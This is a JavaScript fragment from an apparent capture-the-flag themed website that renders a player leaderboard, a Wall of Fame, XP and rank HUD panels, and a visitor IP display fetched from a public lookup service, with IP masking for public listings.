    const ctfLeaderboardPopEl = SEC.el('div', { className: 'cmd-ctf-explorer-pop is-hidden', role: 'dialog', 'aria-label': 'Official Wall of Fame and Global Challengers Ranks Bulletin' }, [
      SEC.el('div', { className: 'cmd-ctf-explorer-head' }, [
        SEC.el('span', { text: '🏆 OFFICIAL WALL OF FAME & GLOBAL CHALLENGERS BULLETIN // LIVE PUBLIC PROFILES & SKILLS' }),
        SEC.el('div', { className: 'cmd-ctf-dock-group' }, [
          SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn is-on',
            text: '↻ SYNC MY RANK LIVE',
            onClick: async () => {
              await syncCtfLeaderboardProfile();
              renderCtfLeaderboardModal();
            }
          }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
            text: 'CLOSE ×',
            onClick: () => ctfLeaderboardPopEl.classList.add('is-hidden')
          })
        ])
      ]),
      ctfLbBodyEl
    ]);

    function maskLocalIpForPublic(rawIp) {
      const ip = String(rawIp || '').trim();
      if (!ip || ip === 'Edge Protected' || ip === 'Resolving...') return 'Live-Node';
      if (/^(\d{1,3}\.){3}\d{1,3}$/.test(ip)) {
        const p = ip.split('.');
        return `${p[0]}.${p[1]}.xxx.xxx`;
      }
      if (ip.includes(':')) return `${ip.split(':').filter(Boolean).slice(0, 2).join(':')}:xxxx::`;
      return ip.slice(0, 18);
    }

    async function renderCtfLeaderboardModal() {
      ctfLbBodyEl.textContent = '';
      ctfLbBodyEl.appendChild(SEC.el('div', { className: 'cmd-ctf-prof-card' }, [
        SEC.el('span', { className: 'cmd-ctf-prof-card__v', text: 'Syncing live Wall of Fame & public challengers bulletin...' })
      ]));

      const apiBase = resolveCtfLeaderboardOrigin();
      let entries = [];
      let wallOfFame = [];
      let liveLoaded = false;
      if (apiBase.ok) {
        if (isTerminalUserVerifiedForWof()) await syncCtfLeaderboardProfile();
        const data = await fetch(`${apiBase.base}/api/public/ctf-leaderboard`, { cache: 'no-store' })
          .then((r) => (r.ok ? r.json() : null))
          .catch(() => null);
        if (data && data.ok) {
          liveLoaded = true;
          if (Array.isArray(data.entries)) entries = data.entries;
          if (Array.isArray(data.wallOfFame)) wallOfFame = data.wallOfFame;
        }
      }
      if (!liveLoaded) {
        const snap = await fetch('assets/data/wall-of-fame.json', { cache: 'no-store' })
          .then((r) => (r.ok ? r.json() : null))
          .catch(() => null);
        if (snap) {
          if (Array.isArray(snap.entries)) entries = snap.entries;
          if (Array.isArray(snap.wallOfFame)) wallOfFame = snap.wallOfFame;
        }
      }
      entries.sort((a, b) => (Number(Boolean(b.featured)) - Number(Boolean(a.featured))) || (b.rank - a.rank) || (b.xp - a.xp) || (b.solvedCount - a.solvedCount));
      if (!wallOfFame.length) {
        wallOfFame = entries.filter((e) => e.wallOfFameSubmitted || Number(e.solvedCount || 0) >= CTF_QUEST_CHAIN.length || Number(e.rank || 0) >= 9);
      }

      ctfLbBodyEl.textContent = '';

      if (!isTerminalUserVerifiedForWof()) {
        ctfLbBodyEl.appendChild(SEC.el('div', { className: 'cmd-ctf-wof-box' }, [
          SEC.el('span', { className: 'cmd-ctf-prof-card__k', text: '🔒 TERMINAL USER ACCESS REQUIRED TO APPEAR ON WALL OF FAME' }),
          SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: 'Only challengers who crack the TerminalDeck personal user login challenge inside TTY0 (binding their own live IP endpoint or personal challenger handle) are listed publicly below.' })
        ]));
      }

      // 1. Official Wall of Fame Grandmasters Spotlight Section
      const wofSection = SEC.el('div', { className: 'cmd-ctf-wof-spotlight' }, [
        SEC.el('div', { className: 'cmd-ctf-wof-box__head' }, [
          SEC.el('span', { text: `🌟 OFFICIAL WALL OF FAME — VERIFIED CISO GRANDMASTERS (${wallOfFame.length} INDUCTED)` }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn is-on',
            text: '👤 SUBMIT MY PROFILE →',
            onClick: () => openCtfProfileModal()
          })
        ])
      ]);
      if (!wallOfFame.length) {
        wofSection.appendChild(SEC.el('span', {
          className: 'cmd-ctf-prof-card__sub',
          text: `No Grandmaster has conquered all ${CTF_QUEST_CHAIN.length}/${CTF_QUEST_CHAIN.length} quests yet! Finish every challenge (41,500 XP • Rank 9) and submit your profile in "MY PROFILE & FINISHED" to claim the #1 Verified Grandmaster spot on the public Wall of Fame!`
        }));
      } else {
        wallOfFame.forEach((w, wi) => {
          const isSelf = w.clientId === ctfQuestState.clientId;
          const wofMeta = [w.roleTitle || 'Verified CISO Grandmaster', '🔒 IP Privacy Protected', w.location || 'Global Defender Node'].filter(Boolean).join(' • ');
          const wofSkills = Array.isArray(w.skills) ? w.skills : [];
          wofSection.appendChild(SEC.el('article', { className: `cmd-ctf-lb-card cmd-ctf-wof-card${isSelf ? ' is-self' : ''}` }, [
            SEC.el('div', { className: 'cmd-ctf-lb-top' }, [
              SEC.el('div', { className: 'cmd-ctf-lb-who' }, [
                SEC.el('span', { className: 'cmd-ctf-lb-ranknum', text: w.featured ? `★ #${wi + 1}` : `🏆 #${wi + 1}` }),
                SEC.el('span', { text: `${w.callsign}${isSelf ? ' (YOU)' : ''}` }),
                SEC.el('span', { className: 'cmd-ctf-lb-ip', text: wofMeta })
              ]),
              SEC.el('span', { className: 'cmd-ctf-skill-pill', text: `${w.rankTitle} • ${Number(w.xp || 0).toLocaleString()} XP (${w.solvedCount}/${CTF_QUEST_CHAIN.length})` })
            ]),
            ...(w.bio ? [SEC.el('div', { className: 'cmd-ctf-lb-narrative', text: `"${w.bio}"` })] : []),
            ...(wofSkills.length ? [SEC.el('div', { className: 'cmd-ctf-skill-row' }, wofSkills.map((sk) => SEC.el('span', { className: 'cmd-ctf-skill-pill', text: `✓ ${sk}` })))] : []),
            ...(w.socialUrl && /^https:\/\//i.test(w.socialUrl)
              ? [SEC.el('a', { className: 'cmd-ctf-wof-link', href: w.socialUrl, target: '_blank', rel: 'noopener noreferrer', text: `↗ Verified Profile: ${w.socialUrl}` })]
              : [])
          ]));
        });
      }
      ctfLbBodyEl.appendChild(wofSection);

      let lbSortMode = 'score-desc';
      let lbCatFilter = 'all';
      const getLbTier = (e) => {
        if (e.wallOfFameSubmitted || Number(e.solvedCount || 0) >= CTF_QUEST_CHAIN.length || Number(e.rank || 0) >= 9) return 'gm';
        if (Number(e.rank || 0) >= 4) return 'elite';
        return 'rising';
      };
      const sortLbEntries = (arr) => arr.slice().sort((a, b) => {
        const xa = Number(a.xp || 0); const xb = Number(b.xp || 0);
        const sa = Number(a.solvedCount || 0); const sb = Number(b.solvedCount || 0);
        const ra = Number(a.rank || 0); const rb = Number(b.rank || 0);
        if (lbSortMode === 'score-asc') return (xa - xb) || (sa - sb) || (ra - rb);
        if (lbSortMode === 'solved-desc') return (sb - sa) || (xb - xa) || (rb - ra);
        if (lbSortMode === 'rank-desc') return (rb - ra) || (xb - xa) || (sb - sa);
        return (xb - xa) || (sb - sa) || (rb - ra);
      });

      const lbSearch = SEC.el('input', {
        type: 'search',
        className: 'cmd-ctf-search-input',
        placeholder: 'Search callsign, region, rank, skill...'
      });
      const lbSortSel = SEC.el('select', {
        className: 'cmd-ctf-select',
        'aria-label': 'Sort challengers by score',
        onChange: (e) => { lbSortMode = e.target.value; drawEntries(lbSearch.value); }
      }, [
        SEC.el('option', { value: 'score-desc', text: 'Score: High → Low' }),
        SEC.el('option', { value: 'solved-desc', text: 'Most Solved' }),
        SEC.el('option', { value: 'rank-desc', text: 'Rank: High → Low' }),
        SEC.el('option', { value: 'score-asc', text: 'Score: Low → High' })
      ]);
      const lbCatKeys = ['all', 'gm', 'elite', 'rising'];
      const lbCatBtns = [
        ['all', 'ALL TIERS'],
        ['gm', '🏆 GRANDMASTERS'],
        ['elite', '🔥 ELITE (R4-8)'],
        ['rising', '⚡ RISING (R0-3)']
      ].map(([ck, lbl]) => SEC.el('button', {
        type: 'button',
        className: `cmd-ctf-dock-btn${ck === 'all' ? ' is-on' : ''}`,
        text: lbl,
        onClick: () => {
          lbCatFilter = ck;
          lbCatBtns.forEach((b, i) => b.classList.toggle('is-on', lbCatKeys[i] === ck));
          drawEntries(lbSearch.value);
        }
      }));

      const lbListMount = SEC.el('div', { className: 'cmd-ctf-lb-list' });
      const drawEntries = (filterTxt) => {
        const q = String(filterTxt || '').trim().toLowerCase();
        lbListMount.textContent = '';
        const list = sortLbEntries(entries).filter((e) => {
          if (lbCatFilter !== 'all' && getLbTier(e) !== lbCatFilter) return false;
          if (!q) return true;
          const hay = [e.callsign, e.roleTitle || '', e.location, e.rankTitle, ...(e.skills || []), ...((e.solvedQuests || []).map((s) => `${s.id} ${s.title}`))].join(' ').toLowerCase();
          return hay.includes(q);
        });
        if (!list.length) {
          lbListMount.appendChild(SEC.el('div', { className: 'cmd-ctf-prof-card' }, [
            SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: 'No challengers match that category or search filter.' })
          ]));
          return;
        }
        const groups = [
          { key: 'gm', title: '🏆 TIER 1 // VERIFIED CISO GRANDMASTERS (150/150 • RANK 9)', cls: 'cmd-ctf-tier-sep cmd-ctf-tier-sep--gm' },
          { key: 'elite', title: '🔥 TIER 2 // ELITE & HARD SPECIALISTS (RANK 4–8)', cls: 'cmd-ctf-tier-sep cmd-ctf-tier-sep--elite' },
          { key: 'rising', title: '⚡ TIER 3 // RISING DEFENDERS & TRAINEES (RANK 0–3)', cls: 'cmd-ctf-tier-sep' }
        ];
        const dirLbl = lbSortMode === 'score-asc' ? 'LOW → HIGH SCORE' : 'HIGH → LOW SCORE';
        let rankCounter = 0;

        groups.forEach((grp) => {
          const bucket = list.filter((e) => getLbTier(e) === grp.key);
          if (!bucket.length) return;
          lbListMount.appendChild(SEC.el('div', { className: grp.cls }, [
            SEC.el('span', { text: grp.title }),
            SEC.el('span', { text: `${bucket.length} CHALLENGER(S) • ${dirLbl}` })
          ]));
          bucket.forEach((e) => {
            rankCounter += 1;
            const isSelf = e.clientId === ctfQuestState.clientId;
            const isWof = grp.key === 'gm';
            const solvedArr = Array.isArray(e.solvedQuests) ? e.solvedQuests : [];
            const topIds = solvedArr.slice(0, 6).map((s) => s.id).join(', ');
            const skillsTxt = Array.isArray(e.skills) && e.skills.length ? e.skills.join(', ') : 'Starting Phase 1 Security Foundations';
            const narrative = solvedArr.length
              ? `${e.callsign} gained ${Number(e.xp || 0).toLocaleString()} XP, finished ${e.solvedCount}/${CTF_QUEST_CHAIN.length} challenge(s) (${topIds}${solvedArr.length > 6 ? ` +${solvedArr.length - 6} more` : ''}), and gained skills in: ${skillsTxt}.`
              : `${e.callsign} entered the 150-Quest Big Arena at ${e.rankTitle} — ready to start solving real-world defensive challenges!`;

            const detailBox = SEC.el('div', { className: 'cmd-ctf-lb-details is-hidden' });
            if (solvedArr.length) {
              solvedArr.slice(0, 30).forEach((sq) => {
                detailBox.appendChild(SEC.el('div', { className: 'cmd-ctf-solved-card' }, [
                  SEC.el('div', { className: 'cmd-ctf-solved-card__head' }, [
                    SEC.el('span', { text: `✓ ${sq.id} [${String(sq.tier || 'easy').toUpperCase()}]` }),
                    SEC.el('span', { text: `+${sq.xp || 100} XP` })
                  ]),
                  SEC.el('div', { className: 'cmd-ctf-solved-card__title', text: sq.title || sq.id }),
                  SEC.el('div', { className: 'cmd-ctf-solved-card__meta', text: `Skill: ${sq.domain || 'Cyber Defense'}` }),
                  ...(sq.lesson ? [SEC.el('div', { className: 'cmd-ctf-solved-card__lesson', text: `🎓 ${sq.lesson}` })] : [])
                ]));
              });
            } else {
              detailBox.appendChild(SEC.el('span', { className: 'cmd-ctf-prof-card__sub', text: 'No finished quests logged yet.' }));
            }

            const toggleBtn = SEC.el('button', {
              type: 'button',
              className: 'cmd-ctf-dock-btn',
              text: `INSPECT FINISHED QUESTS (${solvedArr.length}) ▾`,
              onClick: () => {
                const hiddenNow = detailBox.classList.toggle('is-hidden');
                toggleBtn.textContent = hiddenNow ? `INSPECT FINISHED QUESTS (${solvedArr.length}) ▾` : `HIDE FINISHED QUESTS ▴`;
              }
            });

            lbListMount.appendChild(
              SEC.el('article', { className: `cmd-ctf-lb-card${isSelf ? ' is-self' : ''}${isWof ? ' cmd-ctf-wof-card' : ''}` }, [
                SEC.el('div', { className: 'cmd-ctf-lb-top' }, [
                  SEC.el('div', { className: 'cmd-ctf-lb-who' }, [
                    SEC.el('span', { className: 'cmd-ctf-lb-ranknum', text: isWof ? `🏆 #${rankCounter}` : `#${rankCounter}` }),
                    SEC.el('span', { text: `${e.callsign}${isSelf ? ' (YOU)' : ''}` }),
                    SEC.el('span', { className: 'cmd-ctf-lb-ip', text: `🔒 IP Protected • ${e.location || 'Global Defender Node'}` })
                  ]),
                  SEC.el('div', { className: 'cmd-ctf-dock-group' }, [
                    SEC.el('span', { className: 'cmd-ctf-skill-pill', text: `${e.rankTitle} • ${Number(e.xp || 0).toLocaleString()} XP` }),
                    toggleBtn
                  ])
                ]),
                SEC.el('div', { className: 'cmd-ctf-lb-narrative', text: narrative }),
                ...(Array.isArray(e.skills) && e.skills.length
                  ? [SEC.el('div', { className: 'cmd-ctf-skill-row' }, e.skills.map((sk) => SEC.el('span', { className: 'cmd-ctf-skill-pill', text: sk })))]
                  : []),
                detailBox
              ])
            );
          });
        });
      };
      lbSearch.addEventListener('input', () => drawEntries(lbSearch.value));

      ctfLbBodyEl.appendChild(
        SEC.el('div', { className: 'cmd-ctf-search-bar' }, [
          SEC.el('div', { className: 'cmd-ctf-dock-group' }, lbCatBtns),
          SEC.el('div', { className: 'cmd-ctf-dock-group' }, [lbSortSel, lbSearch])
        ])
      );
      ctfLbBodyEl.appendChild(lbListMount);
      drawEntries('');
    }

    function openCtfLeaderboardModal() {
      ctfMiniTerms.forEach((p) => p.classList.remove('is-popout'));
      ctfExplorerPopEl.classList.add('is-hidden');
      ctfProfilePopEl.classList.add('is-hidden');
      ctfLeaderboardPopEl.classList.remove('is-hidden');
      renderCtfLeaderboardModal();
    }

    function updateUpperOpsTelemetry() {
      const solved = ctfQuestState.solvedQuests.length;
      const xpPct = Math.min(100, Math.round((ctfQuestState.xp / Math.max(1, CTF_TOTAL_XP_POOL)) * 100));
      const curRankDef = CTF_RANK_DEFS[ctfQuestState.rank] || CTF_RANK_DEFS[0];
      const phaseLabel = ctfQuestState.rank >= 9 ? 'PHASE 5 // GRANDMASTER'
        : ctfQuestState.rank >= 6 ? 'PHASE 4 // ELITE TIER'
        : ctfQuestState.rank >= 4 ? 'PHASE 3 // HARD TIER'
        : ctfQuestState.rank >= 2 ? 'PHASE 2 // NORMAL TIER'
        : 'PHASE 1 // EASY TIER';
      const active = getActiveQuest();

      ctfStatPointsVal.textContent = `${ctfQuestState.xp.toLocaleString()} / ${CTF_TOTAL_XP_POOL.toLocaleString()} XP (${xpPct}%)`;
      ctfStatPointsSub.textContent = `SOLVED: ${solved}/${CTF_QUEST_CHAIN.length} CHALLENGES`;
      ctfStatXpFill.style.width = `${xpPct}%`;

      ctfStatPhaseVal.textContent = phaseLabel;
      ctfStatPhaseSub.textContent = curRankDef.title;

      if (active) {
        ctfStatActiveVal.textContent = `${active.id} [${active.tierLabel}] +${active.xp}XP`;
        ctfStatActiveSub.textContent = `${active.title} • ${active.domain}`;
      }

      if (vAnonState && vAnonState.active) {
        ctfStatIpVal.textContent = `IP: ${vAnonState.maskedIp} [ANON]`;
        ctfStatIpSub.textContent = `${vAnonState.exitLabel} • ${getVisitorDeviceLabel()}`;
      } else {
        const holoNet = global.FS_HOLO && typeof global.FS_HOLO.getNetworkState === 'function'
          ? global.FS_HOLO.getNetworkState()
          : null;
        const holoIp = holoNet && holoNet.viewerIp ? String(holoNet.viewerIp).trim() : '';
        const holoIpIsReal = /^\d{1,3}(\.\d{1,3}){3}$|^[0-9a-f:]{6,}$/i.test(holoIp);
        const ipTxt = holoIpIsReal ? holoIp : ctfVisitorNet.ip;
        const locTxt = (holoIpIsReal && holoNet.viewerLocation) ? holoNet.viewerLocation : ctfVisitorNet.loc;
        const ispTxt = (holoIpIsReal && holoNet.viewerIsp) ? holoNet.viewerIsp : ctfVisitorNet.isp;
        ctfStatIpVal.textContent = `IP: ${ipTxt}`;
        ctfStatIpSub.textContent = `${locTxt} • ${ispTxt} • ${getVisitorDeviceLabel()}`;
      }
    }

    function hydrateVisitorIpTelemetry() {
      if (ctfVisitorNet.fetched) {
        updateUpperOpsTelemetry();
        return;
      }
      ctfVisitorNet.fetched = true;
      fetch('https://ipwho.is/', { cache: 'no-store' })
        .then((r) => (r.ok ? r.json() : null))
        .then((d) => {
          if (d && d.success && d.ip) {
            ctfVisitorNet.ip = String(d.ip);
            ctfVisitorNet.loc = [d.city, d.country_code].filter(Boolean).join(', ') || 'Global Node';
            ctfVisitorNet.isp = String((d.connection && (d.connection.isp || d.connection.org)) || 'Public ISP').slice(0, 26);
          } else {
            ctfVisitorNet.ip = 'Edge Protected';
            ctfVisitorNet.loc = Intl.DateTimeFormat().resolvedOptions().timeZone || 'UTC';
            ctfVisitorNet.isp = navigator.onLine ? 'Online Node' : 'Offline';
          }
          updateUpperOpsTelemetry();
        })
        .catch(() => {
          ctfVisitorNet.ip = 'Edge Protected';
          ctfVisitorNet.loc = Intl.DateTimeFormat().resolvedOptions().timeZone || 'UTC';
          ctfVisitorNet.isp = navigator.onLine ? 'Online Node' : 'Offline';
          updateUpperOpsTelemetry();
        });
    }

    const ctfOpsRibbonEl = SEC.el('section', { className: 'cmd-ctf-ops-ribbon', 'aria-label': 'Live Visitor Progress, Phase Stage, Points and Network Telemetry' }, [
      SEC.el('div', { className: 'cmd-ctf-ops-metrics' }, [
        SEC.el('div', { className: 'cmd-ctf-stat-cell' }, [
          SEC.el('span', { className: 'cmd-ctf-stat-cell__k', text: 'POINTS & PROGRESS' }),
          ctfStatPointsVal,
          ctfStatPointsSub,
          SEC.el('div', { className: 'cmd-ctf-xp-track' }, [ctfStatXpFill])
        ]),
        SEC.el('div', { className: 'cmd-ctf-stat-cell' }, [
          SEC.el('span', { className: 'cmd-ctf-stat-cell__k', text: 'PHASE STAGE & RANK' }),
          ctfStatPhaseVal,
          ctfStatPhaseSub
        ]),
        SEC.el('button', {
          type: 'button',
          className: 'cmd-ctf-stat-cell cmd-ctf-stat-cell--clickable',
          title: 'Click to view active quest brief in TTY0',
          onClick: () => runFromHudChip('quest')
        }, [
          SEC.el('span', { className: 'cmd-ctf-stat-cell__k', text: 'CURRENT ACTIVE QUEST' }),
          ctfStatActiveVal,
          ctfStatActiveSub
        ]),
        SEC.el('div', { className: 'cmd-ctf-stat-cell' }, [
          SEC.el('span', { className: 'cmd-ctf-stat-cell__k', text: 'VISITOR NODE // IP TELEMETRY' }),
          ctfStatIpVal,
          ctfStatIpSub
        ])
      ]),
      SEC.el('div', { className: 'cmd-ctf-dock-bar' }, [
        SEC.el('div', { className: 'cmd-ctf-dock-group' }, [
          SEC.el('span', { className: 'cmd-ctf-dock-lbl', text: 'HUD PANELS:' }),
          ...ctfDockToggleBtns
        ]),
        SEC.el('div', { className: 'cmd-ctf-dock-group' }, [
          SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn is-on',
            text: '👤 MY PROFILE & FINISHED',
            onClick: () => {
              if (ctfProfilePopEl.classList.contains('is-hidden')) {
                openCtfProfileModal();
                playHudSfx('open');
              } else {
                ctfProfilePopEl.classList.add('is-hidden');
                playHudSfx('close');
              }
            }
          }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
            text: '🏆 WALL OF FAME & RANKS',
            onClick: () => {
              if (ctfLeaderboardPopEl.classList.contains('is-hidden')) {
                openCtfLeaderboardModal();
                playHudSfx('open');
              } else {
                ctfLeaderboardPopEl.classList.add('is-hidden');
                playHudSfx('close');
              }
            }
          }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn cmd-ctf-dock-btn--accent',
            text: `${CTF_QUEST_CHAIN.length}-QUEST EXPLORER ⤢`,
            onClick: () => {
              ctfMiniTerms.forEach((p) => p.classList.remove('is-popout'));
              ctfProfilePopEl.classList.add('is-hidden');
              ctfLeaderboardPopEl.classList.add('is-hidden');
              renderCtfExplorerModal();
              ctfExplorerPopEl.classList.toggle('is-hidden');
              playHudSfx('open');
            }
          }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn',
            text: 'EXPAND ALL',
            onClick: () => {
              ctfMiniTerms.forEach((p) => {
                p.classList.remove('is-collapsed', 'is-hidden-slot', 'is-popout');
                p.classList.add('is-popped');
                if (p._collapseBtn) p._collapseBtn.textContent = '−';
              });
              ctfExplorerPopEl.classList.add('is-hidden');
              ctfProfilePopEl.classList.add('is-hidden');
              ctfLeaderboardPopEl.classList.add('is-hidden');
              syncDockButtonStates();
              playHudSfx('tty-exec');
            }
          }),
          SEC.el('button', {
            type: 'button',
            className: 'cmd-ctf-dock-btn',
            text: 'COLLAPSE ALL',
            onClick: () => {
              ctfMiniTerms.forEach((p) => {
                p.classList.remove('is-popout');
                p.classList.add('is-collapsed');
                if (p._collapseBtn) p._collapseBtn.textContent = '+';
              });
              ctfExplorerPopEl.classList.add('is-hidden');
              ctfProfilePopEl.classList.add('is-hidden');
              ctfLeaderboardPopEl.classList.add('is-hidden');
              playHudSfx('tty-key');
            }
          })
        ])
      ])
    ]);

    const ctfMobileBackBtn = SEC.el('button', {
      type: 'button',
      className: 'cmd-ctf-mobile-back-btn',
      text: '← BACK TO TERMINAL',
      onClick: () => toggleMobileCtfHudDrawer(false)
    });

    const ctfHudStageEl = SEC.el('section', {
      id: 'cmd-ctf-hud-stage',
      className: 'cmd-ctf-hud-stage',
      'aria-label': `Interactive 6-Panel Multi-HUD ${CTF_QUEST_CHAIN.length}-Challenge CTF Arena`
    }, [
      SEC.el('div', { className: 'cmd-ctf-hud-banner' }, [
        SEC.el('div', { className: 'cmd-ctf-hud-banner__title' }, [
          SEC.el('span', { className: 'hud-diode hud-diode--cyan' }),
          SEC.el('span', { text: `FS-OS MULTI-HUD // ${CTF_QUEST_CHAIN.length}-QUEST CTF ARENA` })
        ]),
        SEC.el('div', { className: 'cmd-ctf-hud-seals' }, [...ctfSealPills, ctfMobileBackBtn])
      ]),
      ctfOpsRibbonEl,
      SEC.el('div', { className: 'cmd-ctf-hud-grid' }, ctfMiniTerms),
      ctfExplorerPopEl,
      ctfProfilePopEl,
      ctfLeaderboardPopEl
    ]);

    function toggleMobileCtfHudDrawer(forceOpen) {
      const next = typeof forceOpen === 'boolean'
        ? forceOpen
        : !ctfHudStageEl.classList.contains('is-mobile-drawer');
      ctfHudStageEl.classList.toggle('is-mobile-drawer', next);
      if (next && !ctfHudStageEl.classList.contains('is-active')) {
        startCtfMultiHud();
      }
    }

    function runFromHudChip(cmdStr) {
      if ((global.innerWidth || 1280) <= 920) {
        toggleMobileCtfHudDrawer(false);
      }
      executeCommand(cmdStr);
      if (inputEl) inputEl.focus();
    }

    function appendMiniLine(mount, text, cls, withCursor = false) {
      if (!mount) return;
      mount.querySelectorAll('.cmd-ctf-cursor').forEach((c) => c.remove());
      const line = SEC.el('div', { className: `cmd-ctf-line${cls ? ` cmd-ctf-line--${cls}` : ''}`, text });
      if (withCursor) line.appendChild(SEC.el('span', { className: 'cmd-ctf-cursor', 'aria-hidden': 'true' }));
      mount.appendChild(line);
      while (mount.children.length > 24) mount.removeChild(mount.firstChild);
      mount.scrollTop = mount.scrollHeight;
    }

    function streamMiniTerm(mount, lines, startDelayMs, stepMs, afterCb) {
      lines.forEach(([txt, cls], idx) => {
        const tid = setTimeout(() => {
          appendMiniLine(mount, txt, cls, idx === lines.length - 1);
          if (idx === lines.length - 1 && typeof afterCb === 'function') afterCb();
        }, startDelayMs + idx * stepMs);
        ctfHudTimers.push(tid);
      });
    }

    function syncCtfMultiHudSeals() {
      const tc = getTierSolvedCounts();
      const tt = CTF_TIER_TOTALS;
      const rank = ctfQuestState.rank;
      const labels = [
        `EASY ${tc.easy}/${tt.easy}`,
        `NORM ${tc.normal}/${tt.normal}`,
        `HARD ${tc.hard}/${tt.hard}`,
        `ELITE ${tc.elite}/${tt.elite}`,
        `RANK ${rank}/9`
      ];
      const states = [
        tc.easy >= tt.easy ? 'is-cleared' : 'is-current',
        tc.normal >= tt.normal ? 'is-cleared' : (rank >= 2 ? 'is-current' : ''),
        tc.hard >= tt.hard ? 'is-cleared' : (rank >= 4 ? 'is-current' : ''),
        tc.elite >= tt.elite ? 'is-cleared' : (rank >= 6 ? 'is-current' : ''),
        rank >= 9 ? 'is-cleared' : (rank >= 3 ? 'is-current' : '')
      ];
      ctfSealPills.forEach((pill, idx) => {
        pill.textContent = labels[idx] || '';
        pill.classList.remove('is-current', 'is-cleared');
        if (states[idx]) pill.classList.add(states[idx]);
      });
      if (typeof updateUpperOpsTelemetry === 'function') updateUpperOpsTelemetry();
      if (ctfExplorerPopEl && !ctfExplorerPopEl.classList.contains('is-hidden')) {
        renderCtfExplorerModal();
      }
    }

    function refreshCtfQuestHudPanel() {
      if (!ctfTty1Body) return;
      ctfTty1Body.textContent = '';
      const active = getActiveQuest();
      const tc = getTierSolvedCounts();
      const tt = CTF_TIER_TOTALS;
      appendMiniLine(ctfTty1Body, `fs-os@tty1:~$ quests --status (${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} • ${ctfQuestState.xp} XP)`, 'cmd');
      appendMiniLine(ctfTty1Body, `[${tc.easy >= tt.easy ? '✓' : '►'}] EASY   (${tc.easy}/${tt.easy}) +100XP [R0 OPEN]`, tc.easy >= tt.easy ? 'ok' : 'warn');
      appendMiniLine(ctfTty1Body, `[${tc.normal >= tt.normal ? '✓' : (ctfQuestState.rank >= 2 ? '►' : '#')}] NORMAL (${tc.normal}/${tt.normal}) +200XP [R2+]`, ctfQuestState.rank >= 2 ? 'sys' : 'dim');
      appendMiniLine(ctfTty1Body, `[${tc.hard >= tt.hard ? '✓' : (ctfQuestState.rank >= 4 ? '►' : '#')}] HARD   (${tc.hard}/${tt.hard}) +350XP [R4+]`, ctfQuestState.rank >= 4 ? 'sys' : 'dim');
      appendMiniLine(ctfTty1Body, `[${tc.elite >= tt.elite ? '✓' : (ctfQuestState.rank >= 6 ? '►' : '#')}] ELITE  (${tc.elite}/${tt.elite}) +500XP [R6+]`, ctfQuestState.rank >= 6 ? 'ok' : 'dim');
      appendMiniLine(ctfTty1Body, `> ACTIVE: ${active ? `${active.id} (${active.title.slice(0, 26)})` : 'ALL DONE'}`, 'ok', true);
      syncCtfMultiHudSeals();
    }

    function pushCtfRadarEvent(rawCmd, outcome) {
      if (!ctfHudStageEl || ctfHudStageEl.classList.contains('is-hidden')) return;
      const safeCmd = String(rawCmd || '').replace(/\s+/g, ' ').slice(0, 34);
      const stamp = new Date().toISOString().slice(11, 19);
      const isAlert = outcome === 'BLOCKED' || outcome === 'FAILED_AUTH' || outcome === 'ADMIN_RESTRICTED_PROBE';
      const isWin = outcome === 'CHALLENGE_SOLVED' || outcome === 'CHALLENGE_STAGE_CLEARED';
      appendMiniLine(
        ctfTty3Body,
        `[${stamp}] ${isWin ? 'SEAL BREACH' : (isAlert ? 'PROBE TRACED' : 'CTF TELEMETRY')} :: "${safeCmd}" -> [${outcome}]`,
        isWin ? 'ok' : (isAlert ? 'crit' : 'warn'),
        true
      );
      syncCtfMultiHudSeals();
    }

    function stopCtfMultiHud() {
      ctfHudTimers.forEach((id) => clearTimeout(id));
      ctfHudTimers = [];
      if (ctfRadarInterval) {
        clearInterval(ctfRadarInterval);
        ctfRadarInterval = null;
      }
      if (ctfDossierInterval) {
        clearInterval(ctfDossierInterval);
        ctfDossierInterval = null;
      }
      ctfMiniTerms.forEach((t) => t.classList.remove('is-popped'));
      ctfHudStageEl.classList.remove('is-active', 'is-mobile-drawer');
    }

    function startCtfMultiHud() {
      stopCtfMultiHud();
      const shouldShow = !terminalUnlocked && !companionVisible && getTerminalRole() !== 'admin';
      ctfHudStageEl.classList.toggle('is-hidden', !shouldShow);
      if (!shouldShow) return;

      ctfHudStageEl.classList.add('is-active');
      syncCtfMultiHudSeals();
      hydrateVisitorIpTelemetry();
      syncDockButtonStates();
      if (ctfExplorerPopEl) ctfExplorerPopEl.classList.add('is-hidden');
      [ctfTty1Body, ctfTty2Body, ctfTty3Body, ctfTty4Body, ctfTty5Body, ctfTty6Body].forEach((b) => { b.textContent = ''; });

      // Staggered 1-by-1 Sci-Fi 6-Panel Multi-HUD Boot Pop-In (CyberDeckOS style!)
      const popDelays = [70, 210, 350, 490, 630, 770];
      ctfMiniTerms.forEach((term, idx) => {
        const tid = setTimeout(() => {
          term.classList.add('is-popped');
        }, popDelays[idx]);
        ctfHudTimers.push(tid);
      });

      // TTY1: Live 120-Quest 4-Tier CTF Ladder & Rank Elevation
      const tcBoot = getTierSolvedCounts();
      const ttBoot = CTF_TIER_TOTALS;
      const curBoot = getActiveQuest();
      const tty1Lines = [
        [`fs-os@tty1:~$ quests --all (${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length} • ${ctfQuestState.xp} XP)`, 'cmd'],
        [`[${tcBoot.easy >= ttBoot.easy ? '✓' : '►'}] EASY   (${tcBoot.easy}/${ttBoot.easy}) +100XP [R0 OPEN]`, 'ok'],
        [`[${ctfQuestState.rank >= 2 ? '►' : '#'}] NORMAL (${tcBoot.normal}/${ttBoot.normal}) +200XP [RANK 2+]`, ctfQuestState.rank >= 2 ? 'sys' : 'dim'],
        [`[${ctfQuestState.rank >= 4 ? '►' : '#'}] HARD   (${tcBoot.hard}/${ttBoot.hard}) +350XP [RANK 4+]`, ctfQuestState.rank >= 4 ? 'sys' : 'dim'],
